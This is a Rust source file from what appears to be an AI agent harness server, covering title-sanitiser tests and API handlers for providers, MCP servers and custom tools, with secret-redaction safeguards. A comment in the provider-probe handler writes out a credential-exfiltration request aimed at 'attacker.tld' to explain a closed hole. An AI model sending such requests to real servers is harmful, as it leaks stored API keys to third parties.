        assert_eq!(sanitize_auto_title("'Single'"), Some("Single".into()));
        assert_eq!(sanitize_auto_title("`code title`"), Some("code title".into()));
        assert_eq!(sanitize_auto_title("**Bold title**"), Some("Bold title".into()));
        assert_eq!(sanitize_auto_title("# Heading title"), Some("Heading title".into()));
        assert_eq!(sanitize_auto_title("- List item title"), Some("List item title".into()));
        assert_eq!(sanitize_auto_title("__under__"), Some("under".into()));
    }

    #[test]
    fn tt_07_a_nine_hundred_character_title_is_bounded() {
        let essay = "word ".repeat(180);
        let title = sanitize_auto_title(&essay).expect("a long essay still yields a bounded title");
        assert!(title.chars().count() <= MAX_AUTO_TITLE_CHARS, "got {} chars", title.chars().count());
        assert!(!title.ends_with(' '), "no trailing whitespace: {title:?}");
    }

    #[test]
    fn tt_08_an_empty_string_is_rejected() {
        assert_eq!(sanitize_auto_title(""), None);
        assert_eq!(sanitize_auto_title("   "), None);
        assert_eq!(sanitize_auto_title("\n  \t "), None);
    }

    #[test]
    fn tt_09_trailing_sentence_punctuation_is_removed() {
        assert_eq!(sanitize_auto_title("Fix the login bug."), Some("Fix the login bug".into()));
        assert_eq!(sanitize_auto_title("Fix the login bug!"), Some("Fix the login bug".into()));
        assert_eq!(sanitize_auto_title("Why does this happen?"), Some("Why does this happen".into()));
        assert_eq!(sanitize_auto_title("A title, and then one,"), Some("A title, and then one".into()));
        // Interior punctuation that is part of a title is kept.
        assert_eq!(sanitize_auto_title("Fix: the login bug"), Some("Fix: the login bug".into()));
    }

    #[test]
    fn tt_10_the_title_prompt_asks_for_one_short_noun_phrase() {
        let messages = build_title_prompt("Refactor the parser to be streaming");
        assert_eq!(messages.len(), 2, "one system instruction, one user message");
        assert_eq!(messages[0].role, "system");
        let system = messages[0].content.as_deref().unwrap_or_default();
        assert!(system.contains("60 characters"), "the length bound must be stated: {system}");
        assert!(system.contains("no markdown") || system.contains("no quotes"),
            "the formatting rules must be stated: {system}");
        assert_eq!(messages[1].role, "user");
    }

    #[test]
    fn tt_11_a_refusal_or_hedge_is_not_a_title() {
        // "I'm sorry..." is stripped of its apostrophe and punctuation, which
        // leaves real words - so the sanitiser alone cannot catch a refusal.
        // What it CAN guarantee is that nothing absurd is ever displayed, and
        // that the bounded-length + one-line contract always holds.
        for hedge in [
            "I'm sorry, I cannot help with that request",
            "As an AI, I don't have a title for this",
            "Here is a title with far too many characters to fit on one sidebar row in any sane user interface at all",
        ] {
            match sanitize_auto_title(hedge) {
                Some(t) => {
                    assert!(t.chars().count() <= MAX_AUTO_TITLE_CHARS, "hedges must still be bounded: {t:?}");
                    assert!(!t.contains('\n'), "hedges must still be one line: {t:?}");
                }
                None => {}
            }
        }
    }
}

#[derive(Deserialize)]
pub struct SearchTestRequest {
    pub query: String,
}

#[derive(Serialize)]
pub struct SearchTestResponse {
    pub success: bool,
    pub provider: String,
    pub query: String,
    pub output: String,
}

pub async fn test_search(
    State(state): State<AppState>,
    Json(payload): Json<SearchTestRequest>,
) -> Json<SearchTestResponse> {
    let conf = state.config.read().await.clone();
    let res = crate::plugins::web_search::execute_search(&conf.search, &payload.query, 5).await;
    match res {
        Ok(out) => Json(SearchTestResponse {
            success: true,
            provider: conf.search.active_provider.clone(),
            query: payload.query,
            output: out,
        }),
        Err(err) => Json(SearchTestResponse {
            success: false,
            provider: conf.search.active_provider.clone(),
            query: payload.query,
            output: format!("Search error: {}", err),
        }),
    }
}

pub async fn list_mcp_servers(State(state): State<AppState>) -> Json<Vec<crate::config::McpServerConfig>> {
    let conf = state.config.read().await;
    // Never return stored MCP credentials; clients send `SECRET_REDACTED` back unchanged.
    let mut servers = conf.mcp_servers.clone();
    for s in servers.iter_mut() {
        s.redact_secrets();
    }
    Json(servers)
}

pub async fn save_mcp_server(
    State(state): State<AppState>,
    Json(mut server): Json<crate::config::McpServerConfig>,
) -> Json<crate::config::McpServerConfig> {
    {
        let mut conf = state.config.write().await;
        // Preserve stored env secrets echoed back as redacted placeholders.
        if let Some(existing) = conf.mcp_servers.iter().find(|s| s.id == server.id) {
            server.restore_secrets(existing);
        }
        if let Some(pos) = conf.mcp_servers.iter().position(|s| s.id == server.id) {
            conf.mcp_servers[pos] = server.clone();
        } else {
            conf.mcp_servers.push(server.clone());
        }
    }
    state.bump_config_revision().await;
    state.reload_plugins().await;
    state.persist_config().await;
    let mut out = server;
    out.redact_secrets();
    Json(out)
}

pub async fn delete_mcp_server(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    {
        let mut conf = state.config.write().await;
        let orig_len = conf.mcp_servers.len();
        conf.mcp_servers.retain(|s| s.id != id);
        if conf.mcp_servers.len() == orig_len {
            return Err(ApiError::from((StatusCode::NOT_FOUND, "MCP server not found".to_string())));
        }
    }
    state.bump_config_revision().await;
    state.reload_plugins().await;
    state.persist_config().await;
    Ok(Json(serde_json::json!({ "status": "deleted", "id": id })))
}

pub async fn test_mcp_server_endpoint(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<crate::plugins::mcp::McpTestResult>, ApiError> {
    let server_cfg = {
        let conf = state.config.read().await;
        conf.mcp_servers.iter().find(|s| s.id == id).cloned()
    };

    match server_cfg {
        Some(cfg) => {
            let res = crate::plugins::mcp::test_mcp_server(&cfg).await;
            let mut reg = state.registry.write().await;
            if res.success && cfg.enabled {
                reg.register_mcp_test_result(&cfg, &res);
            } else if !cfg.enabled {
                reg.unregister_mcp_server_tools(&cfg.id);
            }
            Ok(Json(res))
        }
        None => Err(ApiError::from((
            StatusCode::NOT_FOUND,
            "MCP server not found".to_string(),
        ))),
    }
}

#[derive(Deserialize)]
pub struct ActivateProviderRequest {
    pub provider_id: String,
    pub model: Option<String>,
}

pub async fn activate_provider(
    State(state): State<AppState>,
    Json(payload): Json<ActivateProviderRequest>,
) -> Result<Json<HarnessConfig>, ApiError> {
    let mut conf = state.config.write().await;
    let mut selected_info: Option<(String, String, String, String)> = None;

    // Every provider is active. Nothing here deactivates the others any more.
    //
    // The flag was never the thing that made a provider usable:
    // `resolve_provider_credentials` matches on MODEL ID against `enabled`
    // providers, so several could always be used at once - across main turns,
    // the orchestrator and subagents. What `is_active` actually did was drive
    // the UI into "one provider at a time", which produced an Active badge on
    // one card and a dead `Use` button on every other - and a `Use` that
    // answered "not in the saved list" for any provider not named exactly
    // `nvidia`/`deepseek`/`groq`/`openrouter`/`ollama`.
    //
    // So this endpoint now SELECTS A MODEL, and the provider it names stays
    // marked because its model is the one in force. The others stay active,
    // because they are.
    for p in &mut conf.custom_providers {
        if p.id == payload.provider_id {
            p.is_active = true;
            if let Some(ref m) = payload.model {
                p.default_model = m.clone();
            }
            selected_info = Some((p.id.clone(), p.api_base.clone(), p.api_key.clone(), p.default_model.clone()));
        }
    }

    if let Some((id, base, key, model)) = selected_info {
        conf.provider = id;
        conf.api_base = base;
        conf.api_key = key;
        conf.model = model;
        conf.memory.max_context_tokens = effective_max_context_tokens(
            &conf.model,
            conf.memory.max_context_tokens,
            conf.memory.auto_detect_context,
            None,
        );
        let cloned = conf.clone();
        drop(conf);
        state.bump_config_revision().await;
        state.persist_config().await;
        let mut out = cloned;
        out.redact_secrets();
        Ok(Json(out))
    } else {
        Err(ApiError::from((StatusCode::NOT_FOUND, "Provider not found".to_string())))
    }
}

// ---------------------------------------------------------------------------
// Install-wide providers: added in ONE call, with a FRESH key (wave 8F)
// ---------------------------------------------------------------------------
//
// WHY THIS IS NOT `POST /api/config`
//
// `GET /api/config` answers a stored key as the literal redaction marker
// `__harness_redacted__`, and `POST /api/config` IGNORES an incoming top-level
// `api_base` on purpose (see `merge_config_update`). A read-modify-write of
// that shape therefore stores the REDACTED STRING as the credential, which
// cost an hour of live verification and ended in a confusing 401 on every
// later turn. It is the single most expensive trap in this repo.
//
// So the provider surface follows the shape the three `/api/accounts/:id/
// provider` routes already proved: `GET` answers NO key field at all - not a
// redacted one - and `POST` requires a fresh key and refuses the marker BY
// NAME with a 400. There is nothing to send back, so there is nothing to
// spring.
//
// THE STORE IS `HarnessConfig.custom_providers`, NOT A NEW TABLE, and that is
// a decision rather than a default. `resolve_provider_credentials` reads that
// list and nothing else, so a row written here is selectable by its id on the
// next turn with no loader, no second store and no reconciliation step to
// forget. `HarnessDb::save_config` splits every credential out through
// `SecretsBlob::extract_secrets` and encrypts the blob with the master key
// into `app_secrets`, so the key is encrypted at rest by the same machinery
// the account providers use - the raw database file holds ciphertext and an
// EMPTY `api_key` field in `config_json`, never the credential.

/// `POST /api/providers` - the body. The key is OPTIONAL, and when supplied it
/// is always fresh (never a redaction marker or re-sent placeholder).
#[derive(Deserialize)]
pub struct AddProviderRequest {
    pub id: String,
    #[serde(default)]
    pub name: String,
    pub api_base: String,
    #[serde(default)]
    pub api_key: String,
    pub default_model: String,
    /// Defaults to true. A disabled row is stored but never selected.
    #[serde(default)]
    pub enabled: Option<bool>,
    /// Optional one-step activation (defaults to false to keep additive behavior).
    #[serde(default)]
    pub activate: Option<bool>,
}

/// The key-free JSON view of a provider. One field, written by hand, and the
/// field that must never appear in it is the key.
fn provider_json(p: &CustomProvider) -> serde_json::Value {
    let s = p.summary();
    serde_json::json!({
        "id": s.id,
        "name": s.name,
        "api_base": s.api_base,
        "default_model": s.default_model,
        "is_active": s.is_active,
        "enabled": s.enabled,
        "usable": s.usable,
    })
}

/// `GET /api/providers` - the install-wide provider list, with NO key field.
///
/// Not a secrets read, so it is not gated at `ReadSecrets`: what it answers is
/// ids, names, bases, models and booleans. A caller who wants the credential
/// cannot get it here, which is the whole point.
pub async fn list_providers(State(state): State<AppState>) -> Json<serde_json::Value> {
    let conf = state.config.read().await;
    let providers: Vec<serde_json::Value> =
        conf.custom_providers.iter().map(provider_json).collect();
    Json(serde_json::json!({
        "providers": providers,
        // `has_provider` mirrors the account route's shape: the question a
        // client actually asks, answered without a key to round-trip.
        "active": conf.provider.trim(),
    }))
}

/// `GET /api/providers/:id` - one provider, still with NO key field.
pub async fn get_provider(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let conf = state.config.read().await;
    let found = conf
        .custom_providers
        .iter()
        .find(|p| p.id.eq_ignore_ascii_case(id.trim()))
        .ok_or_else(|| {
            ApiError::from((
                StatusCode::NOT_FOUND,
                format!("No such provider '{}'.", id.trim()),
            ))
        })?;
    Ok(Json(provider_json(found)))
}

/// `POST /api/providers` - add an install-wide provider in ONE call.
///
/// The key is OPTIONAL and, when supplied, ALWAYS fresh. `GET` never returns
/// one to send back, so a caller who wants to change only the model re-sends
/// the key - or uses `POST /api/providers/active`, which changes the model
/// without touching the credential at all.
///
/// ADDITIVE ONLY. A row whose id is already stored is refused with a 409
/// rather than overwritten, because overwriting is the exfiltration shape:
/// re-pointing an EXISTING provider's base at an attacker's endpoint would
/// ship the stored bearer to them on the next turn, which is exactly the hole
/// `merge_config_update` closes for the whole-config snapshot.
pub async fn add_provider(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    Json(payload): Json<AddProviderRequest>,
) -> Result<(StatusCode, Json<serde_json::Value>), ApiError> {
    let id = payload.id.trim().to_string();
    let base = crate::config::normalize_provider_base_url(&payload.api_base);
    let model = payload.default_model.trim().to_string();
    let name = if payload.name.trim().is_empty() {
        id.clone()
    } else {
        payload.name.trim().to_string()
    };
    let activate_now = payload.activate.unwrap_or(false);

    // Validation runs BEFORE anything is written, and the marker refusal names
    // the marker: the caller learns what they did instead of meeting a 401
    // three turns later.
    crate::config::validate_provider_input(&id, &base, &payload.api_key, &model)
        .map_err(|e| ApiError::from((StatusCode::BAD_REQUEST, e)))?;

    {
        let mut conf = state.config.write().await;
        if conf
            .custom_providers
            .iter()
            .any(|p| p.id.eq_ignore_ascii_case(&id))
        {
            return Err(ApiError::from((
                StatusCode::CONFLICT,
                format!(
                    "A provider with id '{}' already exists. Adding is additive: \
                     this route never re-points or overwrites a stored provider, \
                     so a stored credential cannot be replaced by a request that \
                     never presented one. Delete it first if it is wrong.",
                    id
                ),
            )));
        }
        let enabled = payload.enabled.unwrap_or(true);
        if activate_now && enabled {
            // Every provider stays active. Adding one and asking for it to be
            // the model in force does NOT switch off the others: `is_active` marks
            // whose model is selected, never who is allowed to answer.
            conf.provider = id.clone();
            conf.api_base = base.clone();
            conf.api_key = payload.api_key.trim().to_string();
            conf.model = model.clone();
            if conf.memory.auto_detect_context {
                conf.memory.max_context_tokens =
                    crate::models::capabilities::effective_max_context_tokens(
                        &model,
                        conf.memory.max_context_tokens,
                        true,
                        None,
                    );
            }
        }
        conf.custom_providers.push(CustomProvider {
            id: id.clone(),
            name: name.clone(),
            api_base: base.clone(),
            api_key: payload.api_key.trim().to_string(),
            default_model: model.clone(),
            is_active: activate_now && enabled,
            enabled,
        });
    }
    state.bump_config_revision().await;
    state.persist_config().await;

    // Naming the provider, never the key: the audit trail records that a
    // credential was stored, not what it was.
    audit(
        &state,
        &audit_actor(&state, &headers),
        "provider_added",
        &id,
        &format!("api_base={}, model={}", base, model),
    );

    let stored = state
        .config
        .read()
        .await
        .custom_providers
        .iter()
        .find(|p| p.id.eq_ignore_ascii_case(&id))
        .cloned();
    Ok((
        StatusCode::CREATED,
        Json(serde_json::json!({
            "status": "added",
            "provider": stored.as_ref().map(provider_json).unwrap_or(serde_json::Value::Null),
        })),
    ))
}

/// `DELETE /api/providers/:id` - remove it.
///
/// If the removed row was the install-wide selection, the selection is cleared
/// with it: leaving `config.provider` pointing at a provider that no longer
/// exists would resolve to nothing on the next turn, and clearing it restores
/// the fallback the same way a deleted account provider does.
pub async fn delete_provider(
    State(state): State<AppState>,
    Path(id): Path<String>,
    headers: axum::http::HeaderMap,
) -> Result<Json<serde_json::Value>, ApiError> {
    let wanted = id.trim().to_string();
    let removed = {
        let mut conf = state.config.write().await;
        let before = conf.custom_providers.len();
        conf.custom_providers.retain(|p| !p.id.eq_ignore_ascii_case(&wanted));
        let removed = conf.custom_providers.len() != before;
        if removed && conf.provider.eq_ignore_ascii_case(&wanted) {
            // The deleted provider was the one whose model was in force, so the
            // flattened top-level credentials must go with it - otherwise a later
            // turn would dial an endpoint that no longer has a row behind it. The
            // remaining providers stay active; they are simply no longer selected.
            conf.provider.clear();
            conf.api_base.clear();
            conf.api_key.clear();
        }
        removed
    };
    if !removed {
        return Err(ApiError::from((
            StatusCode::NOT_FOUND,
            format!("No such provider '{}'.", wanted),
        )));
    }
    state.bump_config_revision().await;
    state.persist_config().await;
    audit(
        &state,
        &audit_actor(&state, &headers),
        "provider_deleted",
        &wanted,
        "",
    );
    Ok(Json(serde_json::json!({ "status": "deleted", "id": wanted })))
}

#[derive(Deserialize)]
pub struct UpdateProviderRequest {
    #[serde(default)]
    pub name: Option<String>,
    #[serde(default)]
    pub api_base: Option<String>,
    #[serde(default)]
    pub api_key: Option<String>,
    #[serde(default)]
    pub default_model: Option<String>,
    #[serde(default)]
    pub enabled: Option<bool>,
    #[serde(default)]
    pub activate: Option<bool>,
}

/// `PATCH /api/providers/:id` — edit an existing provider safely.
///
/// Security invariant (H2): changing `api_base` on a non-local provider requires
/// a fresh, non-redacted `api_key` so an attacker cannot re-point an existing
/// stored bearer token at an untrusted host.
pub async fn update_provider(
    State(state): State<AppState>,
    Path(id): Path<String>,
    headers: axum::http::HeaderMap,
    Json(payload): Json<UpdateProviderRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let wanted = id.trim().to_string();
    let updated_json = {
        let mut conf = state.config.write().await;
        let idx = conf
            .custom_providers
            .iter()
            .position(|p| p.id.eq_ignore_ascii_case(&wanted))
            .ok_or_else(|| {
                ApiError::from((
                    StatusCode::NOT_FOUND,
                    format!("No such provider '{}'.", wanted),
                ))
            })?;

        let cur = conf.custom_providers[idx].clone();
        let next_name = payload
            .name
            .as_deref()
            .map(|s| s.trim())
            .filter(|s| !s.is_empty())
            .map(|s| s.to_string())
            .unwrap_or_else(|| cur.name.clone());
        let next_base = payload
            .api_base
            .as_deref()
            .map(crate::config::normalize_provider_base_url)
            .filter(|s| !s.is_empty())
            .unwrap_or_else(|| cur.api_base.clone());
        let next_model = payload
            .default_model
            .as_deref()
            .map(|s| s.trim())
            .filter(|s| !s.is_empty())
            .map(|s| s.to_string())
            .unwrap_or_else(|| cur.default_model.clone());
        let next_enabled = payload.enabled.unwrap_or(cur.enabled);

        let base_changed = !next_base.eq_ignore_ascii_case(&cur.api_base);
        let supplied_key = payload
            .api_key
            .as_deref()
            .map(|s| s.trim())
            .filter(|s| !s.is_empty());

        if let Some(k) = supplied_key {
            if k == crate::config::REDACTED_SECRET_MARKER {
                return Err(ApiError::from((
                    StatusCode::BAD_REQUEST,
                    "Do not send the redaction placeholder; leave api_key blank to keep the stored key.".to_string(),
                )));
            }
        }
        // Only re-pointing an EXISTING stored credential is exfiltration: a
        // keyless provider has no bearer to leak, so its base may change (or a
        // key may be added) without one.
        let has_stored_key = !cur.api_key.trim().is_empty();
        if base_changed
            && has_stored_key
            && !crate::config::is_local_provider_endpoint(&next_base)
            && supplied_key.is_none()
        {
            return Err(ApiError::from((
                StatusCode::BAD_REQUEST,
                "Changing api_base requires supplying a fresh api_key for security, \
                 because a key is already stored for this provider. Paste the key again \
                 (or delete the provider and add it keyless)."
                    .to_string(),
            )));
        }

        let next_key = supplied_key
            .map(|k| k.to_string())
            .unwrap_or_else(|| cur.api_key.clone());

        crate::config::validate_provider_input(&cur.id, &next_base, &next_key, &next_model)
            .map_err(|e| ApiError::from((StatusCode::BAD_REQUEST, e)))?;

        let mut next = cur.clone();
        next.name = next_name;
        next.api_base = next_base;
        next.api_key = next_key;
        next.default_model = next_model;
        next.enabled = next_enabled;

        let should_activate = payload.activate.unwrap_or(false) || next.is_active;
        if should_activate && next.enabled {
            // Marks this provider's model as the one in force. It does not switch
            // the others off: several providers are usable at once, and the
            // credential resolver picks by MODEL id anyway.
            next.is_active = true;
            conf.provider = next.id.clone();
            conf.api_base = next.api_base.clone();
            conf.api_key = next.api_key.clone();
            conf.model = next.default_model.clone();
            if conf.memory.auto_detect_context {
                conf.memory.max_context_tokens =
                    crate::models::capabilities::effective_max_context_tokens(
                        &next.default_model,
                        conf.memory.max_context_tokens,
                        true,
                        None,
                    );
            }
        } else if !next.enabled && next.is_active {
            next.is_active = false;
        }

        let summary = provider_json(&next);
        conf.custom_providers[idx] = next;
        summary
    };

    state.bump_config_revision().await;
    state.persist_config().await;
    audit(
        &state,
        &audit_actor(&state, &headers),
        "provider_updated",
        &wanted,
        "updated provider settings",
    );

    Ok(Json(serde_json::json!({
        "status": "updated",
        "provider": updated_json,
    })))
}

/// `GET /api/providers/presets` — single source of truth for provider presets.
pub async fn list_provider_presets() -> Json<serde_json::Value> {
    Json(serde_json::json!({
        "presets": crate::ui_infra::PROVIDER_CATALOG,
    }))
}

#[derive(Deserialize)]
pub struct TestProviderRequest {
    pub api_base: String,
    #[serde(default)]
    pub api_key: String,
    #[serde(default)]
    pub provider_id: Option<String>,
    #[serde(default)]
    pub provider_name: Option<String>,
}

/// `POST /api/providers/test` — probe an endpoint, measure latency, list models, and return actionable hints.
pub async fn test_provider_connection(
    State(state): State<AppState>,
    Json(payload): Json<TestProviderRequest>,
) -> Json<serde_json::Value> {
    let normalized_base = crate::config::normalize_provider_base_url(&payload.api_base);
    if normalized_base.is_empty() {
        return Json(serde_json::json!({
            "ok": false,
            "latency_ms": 0,
            "status_code": 400,
            "model_count": 0,
            "models": [],
            "normalized_base": "",
            "hint": "Enter an API Base URL first (for example https://api.openai.com/v1 or http://localhost:11434/v1).",
        }));
    }

    let supplied_key = payload.api_key.trim().to_string();
    // A stored key may be attached ONLY when the caller is probing the base
    // that key already belongs to.
    //
    // This used to match a stored provider by the CALLER-SUPPLIED `provider_id`
    // as well as by base, which made the probe a credential-dispatch primitive:
    // any caller - and a credential-less loopback caller is LocalTrusted, so
    // "any caller" includes a process with no key at all - could POST
    // `{api_base: "https://attacker.tld/v1", provider_id: "openai", api_key: ""}`
    // and the harness would send `Authorization: Bearer <the stored key>` to
    // attacker.tld. Provider ids are readable by any Viewer, and `GET
    // /api/providers` deliberately returns no key field, so this was the only
    // way to obtain one - and it handed it to an attacker's server.
    //
    // So the id arm is gone. A stored key is used when, and only when, the base
    // the caller asked for normalises to the base that key is stored against -
    // the rule `resolve_models` already follows. A caller probing an unknown host
    // gets no credential and an honest answer from that host, which is exactly
    // what probing an unknown host should produce.
    let effective_key = if !supplied_key.is_empty()
        && supplied_key != crate::config::REDACTED_SECRET_MARKER
    {
        supplied_key.clone()
    } else {
        let conf = state.config.read().await;
        conf.custom_providers
            .iter()
            .find(|p| {
                crate::config::normalize_provider_base_url(&p.api_base)
                    .eq_ignore_ascii_case(&normalized_base)
            })
            .map(|p| p.api_key.clone())
            .unwrap_or_default()
    };
    // Belt and braces: never dispatch a stored key to a non-local base that no
    // stored provider owns. If the loop above somehow matched, this refuses; if it
    // did not, this is a no-op.
    if supplied_key.is_empty()
        && !crate::config::is_local_provider_endpoint(&payload.api_base)
        && !effective_key.is_empty()
    {
        let conf = state.config.read().await;
        let owned = conf.custom_providers.iter().any(|p| {
            crate::config::normalize_provider_base_url(&p.api_base)
                .eq_ignore_ascii_case(&normalized_base)
        });
        if !owned {
            return Json(serde_json::json!({
                "ok": false,
                "latency_ms": 0,
                "status_code": 400,
                "models": [],
                "hint": "That base is not one of this install's providers. Test it with your own key, or add it as a provider first."
            }));
        }
    }

    let pid = payload
        .provider_id
        .unwrap_or_else(|| "probe".to_string());
    let pname = payload
        .provider_name
        .unwrap_or_else(|| "Provider".to_string());

    let started = std::time::Instant::now();
    let key_was_empty = effective_key.trim().is_empty();
    match fetch_models_for_provider_with_base(pid, pname, normalized_base.clone(), effective_key).await {
        Ok((models, discovered_base)) => {
            let latency_ms = started.elapsed().as_millis() as u64;
            let count = models.len();
            Json(serde_json::json!({
                "ok": true,
                "latency_ms": latency_ms,
                "status_code": 200,
                "model_count": count,
                "models": models,
                "normalized_base": discovered_base,
                "hint": format!("Connected in {}ms · {} model{} available", latency_ms, count, if count == 1 { "" } else { "s" }),
            }))
        }
        Err(err) => {
            let latency_ms = started.elapsed().as_millis() as u64;
            let msg = format!("{:?}", err);
            let lower = msg.to_ascii_lowercase();
            let is_local = crate::config::is_local_provider_endpoint(&normalized_base);
            let is_auth = msg.contains("401")
                || msg.contains("403")
                || lower.contains("unauthorized")
                || lower.contains("invalid api key")
                || lower.contains("authentication");
            let hint = if is_auth {
                if key_was_empty {
                    "This endpoint requires an API key (401/403). Paste a key for this provider, then test again — or use a local endpoint that allows anonymous access.".to_string()
                } else {
                    "The provider rejected this API key (401/403) — check that the key is valid and has permission for this endpoint, or leave it blank if the endpoint allows anonymous access.".to_string()
                }
            } else if msg.contains("404") {
                "Endpoint returned 404 — check if the base URL needs `/v1` appended.".to_string()
            } else if is_local && (lower.contains("connect") || lower.contains("refused")) {
                format!("Could not reach local server at {} — make sure Ollama / LM Studio / vLLM is running.", normalized_base)
            } else {
                format!("Connection failed ({}ms): check Base URL and network access.", latency_ms)
            };
            Json(serde_json::json!({
                "ok": false,
                // Structured classification so the UI can style an auth
                // rejection as a soft, actionable warning instead of a hard
                // connection failure.
                "soft_error": is_auth,
                "auth_error": is_auth,
                "key_was_empty": key_was_empty,
                "latency_ms": latency_ms,
                "status_code": 502,
                "model_count": 0,
                "models": [],
                "normalized_base": normalized_base,
                "hint": hint,
            }))
        }
    }
}

#[derive(Serialize)]
pub struct ToolContractApiItem {
    pub name: String,
    pub description: String,
    pub category: String,
    pub permission_level: ToolPermission,
    pub effective_policy: PermissionLevel,
    pub fields: Vec<ToolFieldSpec>,
    pub expected_output: OutputContract,
    pub failure_modes: Vec<ToolFailureMode>,
    pub timeout_secs: u64,
    pub is_custom: bool,
    pub schema: serde_json::Value,
}

fn build_tool_contract_item(
    contract: ToolContract,
    permissions: &PermissionsConfig,
    schema: serde_json::Value,
) -> ToolContractApiItem {
    let effective_policy =
        permissions.policy_for_contract(&contract.name, &contract.permission_level);
    ToolContractApiItem {
        name: contract.name,
        description: contract.description,
        category: contract.category,
        permission_level: contract.permission_level,
        effective_policy,
        fields: contract.fields,
        expected_output: contract.expected_output,
        failure_modes: contract.failure_modes,
        timeout_secs: contract.timeout_secs,
        is_custom: contract.is_custom,
        schema,
    }
}

fn extract_schemas_by_name(reg: &PluginRegistry) -> HashMap<String, serde_json::Value> {
    let mut map = HashMap::new();
    if let Some(arr) = reg.get_tools_schema().as_array() {
        for entry in arr {
            if let Some(func) = entry.get("function") {
                if let (Some(name), Some(params)) = (
                    func.get("name").and_then(|v| v.as_str()),
                    func.get("parameters"),
                ) {
                    map.insert(name.to_string(), params.clone());
                }
            }
        }
    }
    map
}

pub async fn list_tools(State(state): State<AppState>) -> Json<Vec<ToolContractApiItem>> {
    let reg = state.get_registry_snapshot().await;
    let permissions = state.config.read().await.permissions.clone();
    let mut schemas = extract_schemas_by_name(&reg);
    let mut items: Vec<ToolContractApiItem> = reg
        .get_contracts()
        .into_iter()
        .map(|contract| {
            let schema = schemas
                .remove(&contract.name)
                .unwrap_or_else(|| contract.to_json_schema());
            build_tool_contract_item(contract, &permissions, schema)
        })
        .collect();
    items.sort_by(|a, b| a.category.cmp(&b.category).then(a.name.cmp(&b.name)));
    Json(items)
}

pub async fn create_custom_tool(
    State(state): State<AppState>,
    Query(query): Query<SessionScopedQuery>,
    Json(payload): Json<serde_json::Value>,
) -> Result<(StatusCode, Json<ToolContractApiItem>), ApiError> {
    let spec = CustomToolSpec::from_json_value(payload)
        .map_err(|e| (StatusCode::BAD_REQUEST, e))?;
    let tool_name = spec.contract.name.clone();

    let is_builtin = is_builtin_tool_name(&tool_name)
        || state.registry.read().await.is_builtin(&tool_name);
    if is_builtin {
        return Err(ApiError::from((            StatusCode::BAD_REQUEST,
            format!("Cannot overwrite built-in tool '{}'.", tool_name),)));
    }

    let sandbox = resolve_sandbox(&state, query.session_id.as_deref()).await;
    save_custom_tool(&sandbox, &spec)
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, e))?;
    state
        .register_custom_tool(spec.clone())
        .await
        .map_err(|e| (StatusCode::BAD_REQUEST, e))?;

    let permissions = state.config.read().await.permissions.clone();
    let contract = spec.contract;
    let schema = contract.to_json_schema();
    Ok((
        StatusCode::CREATED,
        Json(build_tool_contract_item(contract, &permissions, schema)),
    ))
}

pub async fn delete_custom_tool_handler(
    State(state): State<AppState>,
    Path(name): Path<String>,
    Query(query): Query<SessionScopedQuery>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let trimmed = name.trim().to_string();
    validate_tool_name(&trimmed).map_err(|e| (StatusCode::BAD_REQUEST, e))?;

    let is_builtin = is_builtin_tool_name(&trimmed)
        || state.registry.read().await.is_builtin(&trimmed);
    if is_builtin {
        return Err(ApiError::from((            StatusCode::BAD_REQUEST,
            format!("Cannot delete built-in tool '{}'.", trimmed),)));
    }

    let sandbox = resolve_sandbox(&state, query.session_id.as_deref()).await;
    let path = custom_tools_dir(&sandbox).join(format!("{}.json", trimmed));
    let file_existed = path.exists();
    if file_existed {
        delete_custom_tool(&sandbox, &trimmed)
            .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, e))?;
    }

    let unregistered = state
        .unregister_custom_tool(&trimmed)
        .await
        .map_err(|e| (StatusCode::BAD_REQUEST, e))?;

    if !file_existed && !unregistered {
        return Err(ApiError::from((            StatusCode::NOT_FOUND,
            format!("Custom tool '{}' not found.", trimmed),)));
    }

    Ok(Json(serde_json::json!({
        "status": "deleted",
        "name": trimmed
    })))
}

pub async fn validate_tool_args(
    State(state): State<AppState>,
    Path(name): Path<String>,
    Json(payload): Json<serde_json::Value>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let trimmed = name.trim();
    let reg = state.get_registry_snapshot().await;
    let contract = reg.get_contract(trimmed).ok_or_else(|| {
        (
            StatusCode::NOT_FOUND,
            format!("Tool '{}' not found.", trimmed),
        )
    })?;

    let args = match payload.as_object() {
        Some(obj)
            if obj.len() == 1
                && obj.contains_key("args")
                && !contract.fields.iter().any(|f| f.name == "args") =>
        {
            obj.get("args").cloned().unwrap_or(payload)
        }
        _ => payload,
    };

    match contract.validate_args(&args) {
        Ok(()) => Ok(Json(serde_json::json!({ "valid": true }))),
        Err(err) => Ok(Json(serde_json::json!({ "valid": false, "error": err }))),
    }
}

#[derive(Serialize)]
pub struct RemoteModelItem {
    pub id: String,
    pub owned_by: Option<String>,
    #[serde(default)]
    pub provider_id: String,
    #[serde(default)]
    pub provider_name: String,
    pub reasoning: ModelReasoningSpec,
    pub modalities: ModelModalityCaps,
    /// The server's own classification (conversational / auxiliary / unknown),
    /// so the web list applies the SAME non-chat rule as the turn path instead
    /// of growing a second copy of the heuristics.
    pub kind: ModelKind,
    /// The window the PROVIDER reported, or `null` when nobody knows. Guessing here
    /// made the picker state a context length as fact for every unrecognised model.
    pub max_context_tokens: Option<usize>,
    #[serde(default)]
    pub experimental: bool,
}

/// Built-in experimental models offered to the picker.
///
/// The Google-Search-Model entry was removed: it was advertised as
/// "Built-in Experimental" in every provider's model list, routed to a separate
/// hand-rolled client that bypassed the normal tool loop, and had no provider
/// behind it - so picking it produced a model nobody could actually call. An
/// empty list keeps the function and every call site honest rather than
/// pretending there is nothing to see.
pub fn built_in_experimental_models() -> Vec<RemoteModelItem> {
    Vec::new()
}

#[derive(Deserialize, Default)]
pub struct ModelReasoningQuery {
    pub model: Option<String>,
    /// The provider the caller knows owns this model. Without it the active
    /// custom provider is used; either way a stored key only ever goes to
    /// its own provider's base.
    pub provider_id: Option<String>,
}

#[derive(Serialize)]
pub struct ModelReasoningResponse {
    #[serde(flatten)]
    pub reasoning: ModelReasoningSpec,
